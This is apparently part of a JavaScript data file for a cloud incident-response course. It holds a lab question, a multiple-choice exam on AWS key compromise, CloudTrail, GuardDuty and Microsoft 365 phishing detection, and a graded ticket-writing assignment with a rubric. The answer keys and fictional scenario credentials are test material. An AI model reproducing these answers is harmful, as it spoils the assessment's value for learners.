          { q: 'How many access keys must you deactivate to cut off every key-based path the attacker has? (The backdoor user\'s console password is a separate step.)', accept: ['4', 'four'], hint: 'Count every key the attacker used or created in this account this week, including Monday\'s. Test your answer: contain, advance to 17:00 UTC and look for any attacker API call without an errorCode (a ConsoleLogin with Failure is a blocked attempt).', explain: 'Four: the leaked CI key AKIA4KSTJ3XWN6QBR5ZY, the backdoor key AKIA4KSTV2PLM7HDQ3XA, the key added to adm_jsmith AKIA4KSTF6RYC2WZN7KB, and Monday\'s anovak key AKIA4KSTQ5ZMH6XUB2DE, which is Active again and is used from 203.0.113.55 at 14:20 and 16:35. Miss any one and CloudTrail shows the attacker getting back in. Deactivating the CI key breaks the 14:31 deploy with InvalidClientTokenId, so tell the platform team first. Then remove the console password, or the attacker signs in to the console at 14:58 and makes a fresh key.' }
        ]
      },
      check: {
        title: 'Week 8 exam',
        questions: [
          { q: 'A CloudTrail record shows CreateAccessKey with requestParameters.userName adm_jsmith, made by svc_portal_ci from an unknown IP at 22:21 UTC. What is the MOST important implication?', options: ['adm_jsmith rotated his own key', 'The attacker has created a persistent credential on an existing admin account', 'The CI pipeline is deploying normally', 'The event is routine key rotation, because the CI pipeline manages administrator access keys'], answer: 1, explain: 'A key created for one user by a different, compromised identity from an unknown IP is attacker persistence (T1098.001). It survives deletion of the obvious backdoor user unless it is found and disabled.' },
          { q: 'A trail was stopped with StopLogging, yet CloudTrail data for the following hours still exists. What is the MOST likely reason?', options: ['An organization trail, which member accounts cannot stop, is also recording', 'CloudTrail ignores StopLogging for global service events such as IAM and STS', 'GuardDuty restarts a stopped trail automatically when it raises a finding', 'StopLogging has a 24-hour delay'], answer: 0, explain: 'An organization trail is managed from the management account and cannot be stopped or deleted by member accounts, so it keeps recording after an account trail is stopped.' },
          { q: 'During an active compromise of a CI/CD access key with IAM write permissions, what should the responder do FIRST?', options: ['Open a support case and wait for AWS', 'Terminate every EC2 instance the attacker launched, in every region', 'Deactivate the leaked key and every key the attacker created', 'Delete the CI/CD IAM user'], answer: 2, explain: 'Disabling the credentials stops new attacker actions immediately and is reversible. Deleting users or resources first destroys evidence and can let a missed key keep working.' },
          { q: 'Which control would have prevented the attacker from launching instances in us-west-2 and eu-west-1 even with administrator permissions?', options: ['An S3 bucket policy that denies every request coming from outside Kestrel\'s office IP range', 'An SCP denying any request whose aws:RequestedRegion is not us-east-2 or us-east-1', 'Requiring MFA for every console sign-in in the account', 'VPC Flow Logs on every VPC in the two regions'], answer: 1, explain: 'SCPs apply to every principal in member accounts, including administrators, and a region-deny SCP blocks API calls to unused regions. Logging and MFA do not stop a key-based call.' },
          { q: 'What is the best long-term fix for a CI/CD pipeline that needs AWS access?', options: ['Store the key in the container image\'s environment file', 'Give it AdministratorAccess so deploys never fail', 'Keep the long-term key but store it in AWS Secrets Manager and rotate it automatically every 90 days', 'Use OIDC federation so each job assumes a role and receives short-lived ASIA credentials'], answer: 3, explain: 'Federation removes the long-term secret entirely. Rotation reduces exposure time but still leaves a key that can leak.' },
          { q: 'Sign-in logs show a successful sign-in from an unfamiliar hosting IP with "MFA successfully completed" and no device ID, two minutes after the user clicked an email link. Ten minutes later, another IP signs in with "MFA requirement satisfied by claim in the token". Which technique pair fits BEST?', options: ['T1621 MFA Request Generation, then T1098.005 Device Registration', 'T1566.001 Spearphishing Attachment, then T1204.002 Malicious File', 'T1110.003 Password Spraying, then T1078 Valid Accounts', 'T1557 Adversary-in-the-Middle, then T1550.004 Web Session Cookie'], answer: 3, explain: 'The first sign-in is the AiTM proxy completing MFA on the victim\'s behalf. The second is the stolen session cookie being replayed.' },
          { q: 'Which OfficeActivity parameters, together, BEST indicate a BEC hiding rule?', options: ['Name ".", SubjectOrBodyContainsWords "invoice;wire", MoveToFolder RSS Feeds, MarkAsRead True', 'Name "OOF", AutoReply True', 'Name "Archive 2025", MoveToFolder Archive, older than 365 days', 'Name "Team updates", From dwhitfield@kestrelmfg.example, MoveToFolder Team Updates, MarkAsRead True'], answer: 0, explain: 'A punctuation name, finance keywords, a rarely viewed folder and MarkAsRead hide the victim\'s replies from the real user (T1564.008).' },
          { q: 'After an AiTM compromise, which action ends the attacker\'s access through the stolen session?', options: ['Deleting the phishing email from every mailbox in the tenant', 'Changing the user\'s display name', 'Revoking the user\'s sessions and refresh tokens', 'Enabling SMS-based MFA on the account'], answer: 2, explain: 'A session cookie or refresh token remains valid until revoked or expired. Revocation (Revoke-MgUserSignInSession or the portal\'s Revoke sessions) invalidates them.' },
          { q: 'A CloudTrail GetObject record for kestrel-portal-uploads shows sourceIPAddress 10.100.12.41 and vpcEndpointId vpce-0c4f1a2b3d4e5f607. What does this tell the analyst?', options: ['The request came from the internet through a NAT gateway', 'The request came from inside the VPC through an S3 VPC endpoint', 'The bucket is public, so the caller did not need any credentials', 'The call failed'], answer: 1, explain: 'A private source IP plus a vpcEndpointId means the request traveled through a VPC endpoint from an instance inside Kestrel\'s VPC, which is how the portal servers reach S3.' },
          { q: 'Which statement about GuardDuty is correct?', options: ['It blocks malicious API calls automatically', 'It is global, so enabling it once in any region covers every region in the account', 'It is regional, so a region where it is not enabled produces no findings', 'It requires you to ship CloudTrail to it manually'], answer: 2, explain: 'GuardDuty is enabled per region. That is why attackers favor unused regions and why best practice is to enable it everywhere from a delegated administrator.' },
          { q: 'Which KQL query lists inbox rule creation and edits with the client IP, using real Sentinel table and operation names?', options: ['OfficeActivity | where Operation in ("New-InboxRule", "Set-InboxRule") | project TimeGenerated, UserId, ClientIP, Parameters', 'SigninLogs | where OperationName == "New-InboxRule" | project TimeGenerated, UserPrincipalName, IPAddress', 'AuditLogs | where OperationName in ("New-InboxRule", "Set-InboxRule") | project TimeGenerated, InitiatedBy', 'OfficeActivity | search InboxRule | stats count by ip'], answer: 0, explain: 'Inbox rule cmdlets are in OfficeActivity with Operation New-InboxRule and Set-InboxRule. SigninLogs and AuditLogs do not hold them, and the search ... | stats option mixes in SPL.' },
          { q: 'An attacker\'s RunInstances call returns errorCode Client.VcpuLimitExceeded in ap-southeast-1. What should the analyst record?', options: ['The attacker has no EC2 permissions', 'The error means GuardDuty blocked the launch, so the region is already fully protected', 'Instances are running in ap-southeast-1 but are not billed yet', 'The launch failed on quota, but it shows intent and the region must still be checked'], answer: 3, explain: 'A failed call proves intent and permissions but produced no instance. Record it, and still check the region for anything else the attacker created.' },
          { q: 'Which pair of CloudTrail events should the SOC alert on as possible attempts to blind monitoring?', options: ['DescribeInstances and ListBuckets', 'StopLogging and DeleteTrail', 'GetObject and PutObject', 'ConsoleLogin and GetCallerIdentity'], answer: 1, explain: 'StopLogging and DeleteTrail (along with UpdateTrail and PutEventSelectors) disable or narrow CloudTrail, which is T1685.002.' },
          { q: 'Before terminating the attacker\'s mining instances, why should the responder snapshot one instance\'s volume?', options: ['To preserve the miner, its configuration and any attacker tooling as evidence', 'AWS requires a snapshot before an instance with termination protection can be terminated', 'To restore the instance for Kestrel\'s own use', 'Snapshots speed up termination'], answer: 0, explain: 'Termination deletes the root volume by default. A snapshot keeps the evidence for analysis, such as the mining pool address and the attacker\'s scripts.' },
          { q: 'A user consented to an unverified app requesting Mail.ReadWrite, Mail.Send and offline_access. Which preventive control would MOST reduce this risk tenant-wide?', options: ['Blocking all outside email that links to an app consent page', 'Requiring longer passwords and a reset after every consent alert', 'Limiting user consent to verified publishers and low-risk permissions, with admin review', 'Disabling the RSS Feeds folder in every mailbox through Exchange policy'], answer: 2, explain: 'Consent settings decide which apps users can approve on their own. Requiring admin review for high-risk mail scopes stops illicit consent grants (T1528).' }
        ]
      },
      submit: {
        prompt: 'Write the complete cloud incident ticket for "Keys to the kingdom": summary and severity, affected identities, keys, regions and instance IDs, a timeline in UTC and CST from the image push to detection, evidence for each finding (eventName, time, key), ATT&CK mapping, containment and recovery steps in order, and root cause with at least four prevention controls. Write it so another analyst could pick it up cold.',
        minWords: 300,
        rubric: ['Scope is complete: leaked key, backdoor user and its key, the extra adm_jsmith key, the stopped trail, 7 instances in 2 regions plus the failed attempt', 'Timeline is accurate in UTC and CST, with the delay between first use and detection called out', 'Containment is correctly ordered (credentials first, logging restored, evidence preserved before termination)', 'ATT&CK techniques are correct and tied to evidence', 'Root cause and at least four specific prevention controls (OIDC federation, least privilege, region SCP, GuardDuty in all regions, secret scanning, cost alerts)'],
        portfolio: true
      }
    }
  ]
});
